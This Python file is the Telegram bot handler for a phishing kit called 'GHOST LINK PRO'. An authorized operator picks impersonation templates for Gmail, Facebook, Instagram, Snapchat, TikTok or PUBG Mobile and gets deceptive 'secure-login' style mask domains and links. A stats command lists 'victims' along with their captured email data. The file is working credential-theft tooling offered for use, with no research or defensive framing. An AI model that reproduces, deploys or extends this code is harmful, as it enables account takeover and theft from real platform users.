"""
GHOST LINK PRO — Telegram Bot Handler
Async bot logic with ConversationHandler for link generation.
"""

import asyncio
import random
import string
import logging
from datetime import datetime
from typing import Dict

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.constants import ParseMode
from telegram.ext import (
    Application, CommandHandler, ContextTypes,
    CallbackQueryHandler, ConversationHandler,
    MessageHandler, filters
)

from config import Config, TEMPLATES
from data_manager import data_manager, Link

logger = logging.getLogger(__name__)

# Conversation states
(CHOOSING_TEMPLATE, CHOOSING_DOMAIN, ENTERING_CUSTOM_DOMAIN, 
 ENTERING_SLUG, GENERATING) = range(5)

def generate_id(length: int = 16) -> str:
    """Generate cryptographically secure random ID."""
    chars = string.ascii_letters + string.digits
    return ''.join(random.SystemRandom().choice(chars) for _ in range(length))

def generate_slug() -> str:
    """Generate human-readable slug."""
    adjectives = ['secure', 'verify', 'auth', 'login', 'account', 'access']
    nouns = ['portal', 'hub', 'center', 'gateway', 'entry', 'checkpoint']
    return f"{random.choice(adjectives)}-{random.choice(nouns)}-{random.randint(100,999)}"

def is_authorized(user_id: int) -> bool:
    return user_id == Config.AUTHORIZED_USER_ID

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    """Start conversation."""
    user = update.effective_user
    
    if not is_authorized(user.id):
        await update.message.reply_text("⛔️ Unauthorized access.")
        return ConversationHandler.END
    
    welcome = '''
🕷️ <b>GHOST LINK PRO v2.0</b>
<code>Cloud Edition</code>

👤 <b>User:</b> <code>{user_id}</code>
🌐 <b>Base URL:</b> <code>{base_url}</code>

📋 <b>Select Platform:</b>
'''.format(user_id=user.id, base_url=Config.BASE_URL)
    
    keyboard = [
        [InlineKeyboardButton("📧 Gmail", callback_data='tpl_gmail'),
         InlineKeyboardButton("📘 Facebook", callback_data='tpl_facebook')],
        [InlineKeyboardButton("📸 Instagram", callback_data='tpl_instagram'),
         InlineKeyboardButton("👻 Snapchat", callback_data='tpl_snapchat')],
        [InlineKeyboardButton("🎵 TikTok", callback_data='tpl_tiktok'),
         InlineKeyboardButton("🎮 PUBG Mobile", callback_data='tpl_pubg')],
    ]
    
    await update.message.reply_text(
        welcome,
        parse_mode=ParseMode.HTML,
        reply_markup=InlineKeyboardMarkup(keyboard)
    )
    return CHOOSING_TEMPLATE

async def template_selected(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    """Handle template selection."""
    query = update.callback_query
    await query.answer()
    
    template = query.data.replace('tpl_', '')
    context.user_data['template'] = template
    template_info = TEMPLATES.get(template, {})
    
    text = f'''
🎭 <b>Selected:</b> {template_info.get('emoji', '')} {template_info.get('name', template)}

🌐 <b>Choose Domain Configuration:</b>
'''
    keyboard = [
        [InlineKeyboardButton("🎲 Auto Random Domain", callback_data='dom_random')],
        [InlineKeyboardButton("✏️ Custom Domain", callback_data='dom_custom')],
        [InlineKeyboardButton("🏷️ Custom URL Slug", callback_data='dom_slug')],
        [InlineKeyboardButton("🔙 Back", callback_data='back_start')]
    ]
    
    await query.edit_message_text(
        text,
        parse_mode=ParseMode.HTML,
        reply_markup=InlineKeyboardMarkup(keyboard)
    )
    return CHOOSING_DOMAIN

async def domain_type_selected(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    """Handle domain type selection."""
    query = update.callback_query
    await query.answer()
    
    choice = query.data
    
    if choice == 'back_start':
        return await start(update, context)
    
    if choice == 'dom_random':
        domain = f"https://secure-{generate_slug()}.com"
        context.user_data['domain'] = domain
        context.user_data['slug'] = generate_id()
        return await confirm_and_create(update, context)
    
    elif choice == 'dom_custom':
        text = '''
✏️ <b>Enter your custom domain:</b>

<i>Examples:</i>
<code>https://verify-account.com</code>
<code>secure-login.net</code>
'''
        await query.edit_message_text(text, parse_mode=ParseMode.HTML)
        return ENTERING_CUSTOM_DOMAIN
    
    elif choice == 'dom_slug':
        text = '''
🏷️ <b>Enter custom URL slug:</b>

<i>This will create:</i>
<code>{base}/s/your-slug</code>

<i>Example:</i> <code>login-verification</code>
'''.format(base=Config.BASE_URL)
        await query.edit_message_text(text, parse_mode=ParseMode.HTML)
        return ENTERING_SLUG

async def receive_custom_domain(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    """Process custom domain input."""
    domain = update.message.text.strip()
    
    if not domain.startswith(('http://', 'https://')):
        domain = 'https://' + domain
    
    # Basic validation
    if '.' not in domain:
        await update.message.reply_text(
            "❌ <b>Invalid domain!</b>\nTry again:",
            parse_mode=ParseMode.HTML
        )
        return ENTERING_CUSTOM_DOMAIN
    
    context.user_data['domain'] = domain
    context.user_data['slug'] = generate_id()
    return await confirm_and_create(update, context)

async def receive_slug(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    """Process custom slug input."""
    slug = update.message.text.strip().lower()
    
    # Validate slug format
    if not re.match(r'^[a-z0-9\-]+$', slug):
        await update.message.reply_text(
            "❌ <b>Invalid slug!</b>\nUse only letters, numbers, and hyphens.\nTry again:",
            parse_mode=ParseMode.HTML
        )
        return ENTERING_SLUG
    
    # Check uniqueness
    existing = data_manager.get_link_by_slug(slug)
    if existing:
        await update.message.reply_text(
            "❌ <b>Slug already in use!</b>\nTry another:",
            parse_mode=ParseMode.HTML
        )
        return ENTERING_SLUG
    
    context.user_data['domain'] = f"https://{slug}.com"
    context.user_data['slug'] = slug
    return await confirm_and_create(update, context)

async def confirm_and_create(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    """Create link and send confirmation."""
    user_id = update.effective_user.id
    template = context.user_data['template']
    domain = context.user_data['domain']
    slug = context.user_data['slug']
    link_id = generate_id()
    
    # Create link record
    link = Link(
        id=link_id,
        template=template,
        domain=domain,
        slug=slug,
        created_by=user_id,
        created_at=datetime.now().isoformat()
    )
    data_manager.create_link(link)
    
    # Generate URLs
    base_url = Config.BASE_URL.rstrip('/')
    direct_url = f"{base_url}/link/{link_id}"
    slug_url = f"{base_url}/s/{slug}"
    
    template_info = TEMPLATES.get(template, {})
    
    text = f'''
✅ <b>LINK CREATED SUCCESSFULLY!</b>

🎭 <b>Platform:</b> {template_info.get('emoji', '')} {template_info.get('name', template)}
🌐 <b>Mask Domain:</b> <code>{domain}</code>

🔗 <b>Direct URL:</b>
<code>{direct_url}</code>

🏷️ <b>Slug URL:</b>
<code>{slug_url}</code>

📊 <code>/stats</code> — View statistics
'''
    
    keyboard = [
        [InlineKeyboardButton("🔗 Open Direct Link", url=direct_url)],
        [InlineKeyboardButton("🏷️ Open Slug Link", url=slug_url)],
        [InlineKeyboardButton("➕ Create Another", callback_data='new_link')]
    ]
    
    if update.callback_query:
        await update.callback_query.edit_message_text(
            text,
            parse_mode=ParseMode.HTML,
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    else:
        await update.message.reply_text(
            text,
            parse_mode=ParseMode.HTML,
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    return ConversationHandler.END

async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    """Show statistics."""
    user = update.effective_user
    
    if not is_authorized(user.id):
        return
    
    stats = data_manager.get_stats(user.id)
    
    text = f'''
📊 <b>GHOST LINK PRO STATISTICS</b>

🔗 <b>Total Links:</b> {stats['total_links']}
✅ <b>Active:</b> {stats['active_links']}
👥 <b>Victims:</b> {stats['total_victims']}
👆 <b>Clicks:</b> {stats['total_clicks']}

🕷️ <b>Recent Activity:</b>
'''
    
    if stats['recent_victims']:
        for i, victim in enumerate(stats['recent_victims'][-5:], 1):
            link = data_manager.get_link(victim['link_id'])
            platform = TEMPLATES.get(link.template, {}).get('name', 'Unknown') if link else 'Unknown'
            email = list(victim['data'].values())[0] if victim['data'] else 'N/A'
            text += f'\n{i}. 🎭 <b>{platform}</b> | 📧 <code>{str(email)[:30]}</code>'
    else:
        text += '\n<i>No victims yet...</i>'
    
    await update.message.reply_text(text, parse_mode=ParseMode.HTML)

async def cancel(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    """Cancel conversation."""
    await update.message.reply_text(
        "❌ <b>Cancelled.</b>\nSend /start to begin.",
        parse_mode=ParseMode.HTML
    )
    return ConversationHandler.END

async def error_handler(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    """Handle errors."""
    logger.error(f"Update {update} caused error: {context.error}")
    if update and update.effective_message:
        await update.effective_message.reply_text(
            "⚠️ <b>An error occurred.</b>\nUse /start to restart.",
            parse_mode=ParseMode.HTML
        )

def build_application() -> Application:
    """Build and configure bot application."""
    app = Application.builder().token(Config.BOT_TOKEN).build()
    
    conv_handler = ConversationHandler(
        entry_points=[CommandHandler("start", start)],
        states={
            CHOOSING_TEMPLATE: [
                CallbackQueryHandler(template_selected, pattern='^tpl_')
            ],
            CHOOSING_DOMAIN: [
                CallbackQueryHandler(domain_type_selected, pattern='^dom_'),
                CallbackQueryHandler(start, pattern='^back_start')
            ],
            ENTERING_CUSTOM_DOMAIN: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, receive_custom_domain)
            ],
            ENTERING_SLUG: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, receive_slug)
            ],
        },
        fallbacks=[
            CommandHandler("cancel", cancel),
            CommandHandler("start", start),
            CallbackQueryHandler(start, pattern='^new_link$')
        ],
    )
    
    app.add_handler(conv_handler)
    app.add_handler(CommandHandler("stats", stats_command))
    app.add_error_handler(error_handler)
    
    return app

# Import re for slug validation
import re